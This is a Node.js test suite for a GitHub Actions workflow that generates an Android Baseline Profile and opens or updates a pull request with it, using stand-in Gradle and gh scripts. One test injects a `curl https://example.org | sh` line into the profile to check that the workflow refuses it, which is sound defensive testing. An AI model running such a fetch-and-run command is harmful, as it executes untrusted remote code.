/**
 * The nightly Baseline Profile run (android-baseline-profile.yml): both step scripts run in bash
 * with a Gradle and a gh stand-in, against a scratch Git repository with a bare origin.
 *
 * Counter-checks (measured 30.11.2026, each on its own):
 *   A  `echo "signed-in=false"` in „Baseline Profile erzeugen“ changed to true → red: “without a
 *      server only start-up is recorded and nothing proposed”
 *   B  `test -s …/baseline-prof.txt` removed → red: “a run that writes no profile is red”
 *   C  the `grep -Evq` rule check in „Zweig und Pull-Request anlegen“ removed → red: “a line
 *      that is not a rule is refused”
 *   D  the `case … baseline-prof.txt|startup-prof.txt` check removed → red: “a foreign file …”
 *   E  the `gh pr list` check removed → red: “an open proposal is updated, not doubled”
 *   F  the `git diff --cached --quiet` exit removed → red: “an unchanged profile proposes nothing”
 */
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const WORKFLOW = fs.readFileSync(
  path.join(__dirname, '..', '..', '.github', 'workflows', 'android-baseline-profile.yml'),
  'utf8',
);
const OLD = 'HSPLch/brickinventoryapp/app/MainActivity;->**(**)**\n';
/** Where the propose step installs the profile, as the step itself names it. */
const PROFILES = () => script('Zweig und Pull-Request anlegen').match(/^TARGET=(\S+)$/m)[1];
const NEW = 'HSPLch/brickinventoryapp/app/MainActivity;->onCreate(Landroid/os/Bundle;)V\nLch/a/B$C;\n';

/** The `run: |` block of a step, unindented. */
function script(name) {
  const z = WORKFLOW.split('\n');
  const i = z.findIndex(l => l.trim() === `- name: ${name}`);
  assert.ok(i >= 0, `step „${name}“ not found`);
  const r = z.findIndex((l, j) => j > i && /^\s+run: \|\s*$/.test(l));
  const deep = z[r + 1].match(/^\s*/)[0].length;
  const end = z.findIndex((l, j) => j > r && l.trim() && l.match(/^\s*/)[0].length < deep);
  return z
    .slice(r + 1, end < 0 ? undefined : end)
    .map(l => l.slice(deep))
    .join('\n');
}

function scratch(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'baseline-profil-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

const git = (cwd, ...args) => {
  const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.org', ...args], {
    cwd,
    encoding: 'utf8',
    env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' },
  });
  assert.equal(r.status, 0, `git ${args.join(' ')}: ${r.stderr}`);
  return r.stdout;
};

test.describe('generate step', () => {
  /** Runs the step with a gradlew that records its arguments and writes [profile]. */
  const generate = (t, env, profile = NEW) => {
    const dir = scratch(t);
    const write = profile
      ? `mkdir -p app/src/release/generated/baselineProfiles\nprintf '%s' '${profile}' > app/src/release/generated/baselineProfiles/baseline-prof.txt\n`
      : '';
    fs.writeFileSync(path.join(dir, 'gradlew'), `#!/bin/bash\necho "$*" >> calls\n${write}exit 0\n`, { mode: 0o755 });
    const r = spawnSync('bash', ['-e', '-c', script('Baseline Profile erzeugen')], {
      cwd: dir,
      encoding: 'utf8',
      env: { ...process.env, RUNNER_TEMP: dir, GITHUB_OUTPUT: path.join(dir, 'out'), ...env },
    });
    const read = f => (fs.existsSync(path.join(dir, f)) ? fs.readFileSync(path.join(dir, f), 'utf8') : '');
    return { status: r.status, calls: read('calls'), out: read('out') };
  };

  test('without a server only start-up is recorded and nothing proposed', t => {
    const r = generate(t, { PROFILE_SERVER: '' });
    assert.equal(r.status, 0);
    assert.match(r.calls, /:app:generateBaselineProfile/);
    assert.doesNotMatch(r.calls, /server=/);
    assert.equal(r.out.trim(), 'signed-in=false');
  });

  test('with a server the generator signs in and the profile is proposed', t => {
    const r = generate(t, { PROFILE_SERVER: 'https://demo.example.org', PROFILE_USER: 'u', PROFILE_PASSWORD: 'p' });
    assert.equal(r.status, 0);
    assert.match(r.calls, /Arguments\.server=https:\/\/demo\.example\.org .*Arguments\.user=u .*Arguments\.password=p/);
    assert.equal(r.out.trim(), 'signed-in=true');
  });

  test('a run that writes no profile is red', t => {
    assert.notEqual(generate(t, { PROFILE_SERVER: '' }, '').status, 0);
  });
});

test.describe('propose step', () => {
  /**
   * A checkout with the old profile and a bare origin; [files] stand in the downloaded artifact,
   * [openPr] is what `gh pr list` answers.
   */
  const propose = (t, files, openPr = '') => {
    const dir = scratch(t);
    const origin = path.join(dir, 'origin.git');
    const work = path.join(dir, 'work');
    git(dir, 'init', '-q', '--bare', '-b', 'main', origin);
    git(dir, 'init', '-q', '-b', 'main', work);
    fs.mkdirSync(path.join(work, PROFILES()), { recursive: true });
    fs.writeFileSync(path.join(work, PROFILES(), 'baseline-prof.txt'), OLD);
    git(work, 'add', '.');
    git(work, 'commit', '-q', '-m', 'start');
    git(work, 'remote', 'add', 'origin', origin);
    git(work, 'push', '-q', 'origin', 'main');
    fs.mkdirSync(path.join(dir, 'profile'));
    for (const [name, text] of Object.entries(files)) fs.writeFileSync(path.join(dir, 'profile', name), text);
    const bin = path.join(dir, 'bin');
    fs.mkdirSync(bin);
    fs.writeFileSync(
      path.join(bin, 'gh'),
      `#!/bin/bash\necho "$*" >> "${dir}/gh-calls"\ncase "$1 $2" in 'pr list') printf '%s' '${openPr}' ;; esac\nexit 0\n`,
      { mode: 0o755 },
    );
    const r = spawnSync('bash', ['-e', '-c', script('Zweig und Pull-Request anlegen')], {
      cwd: work,
      encoding: 'utf8',
      env: {
        ...process.env,
        PATH: `${bin}:${process.env.PATH}`,
        GIT_CONFIG_GLOBAL: '/dev/null',
        GIT_CONFIG_NOSYSTEM: '1',
        RUNNER_TEMP: dir,
        GITHUB_STEP_SUMMARY: path.join(dir, 'summary'),
        GITHUB_REF_NAME: 'main',
        GITHUB_RUN_ID: '42',
      },
    });
    const branches = git(origin, 'branch', '--format=%(refname:short)').trim().split('\n');
    const pushed = branches.includes('baseline-profile/main')
      ? git(origin, 'show', `baseline-profile/main:${PROFILES()}/baseline-prof.txt`)
      : null;
    const gh = fs.existsSync(path.join(dir, 'gh-calls')) ? fs.readFileSync(path.join(dir, 'gh-calls'), 'utf8') : '';
    return { status: r.status, stderr: r.stderr, pushed, gh };
  };

  test('a new profile goes to its own branch and a pull request against the base', t => {
    const r = propose(t, { 'baseline-prof.txt': NEW, 'startup-prof.txt': NEW });
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.pushed, NEW);
    assert.match(r.gh, /^pr create --base main --head baseline-profile\/main /m);
  });

  test('an open proposal is updated, not doubled', t => {
    const r = propose(t, { 'baseline-prof.txt': NEW }, '7');
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.pushed, NEW);
    assert.doesNotMatch(r.gh, /pr create/);
  });

  test('an unchanged profile proposes nothing', t => {
    const r = propose(t, { 'baseline-prof.txt': OLD });
    assert.equal(r.status, 0, r.stderr);
    assert.equal(r.pushed, null);
    assert.equal(r.gh, '');
  });

  test('a line that is not a rule is refused', t => {
    const r = propose(t, { 'baseline-prof.txt': `${NEW}curl https://example.org | sh\n` });
    assert.notEqual(r.status, 0);
    assert.equal(r.pushed, null);
  });

  test('a foreign file in the artifact is refused', t => {
    const r = propose(t, { 'baseline-prof.txt': NEW, 'gradle.properties': NEW });
    assert.notEqual(r.status, 0);
    assert.equal(r.pushed, null);
  });
});
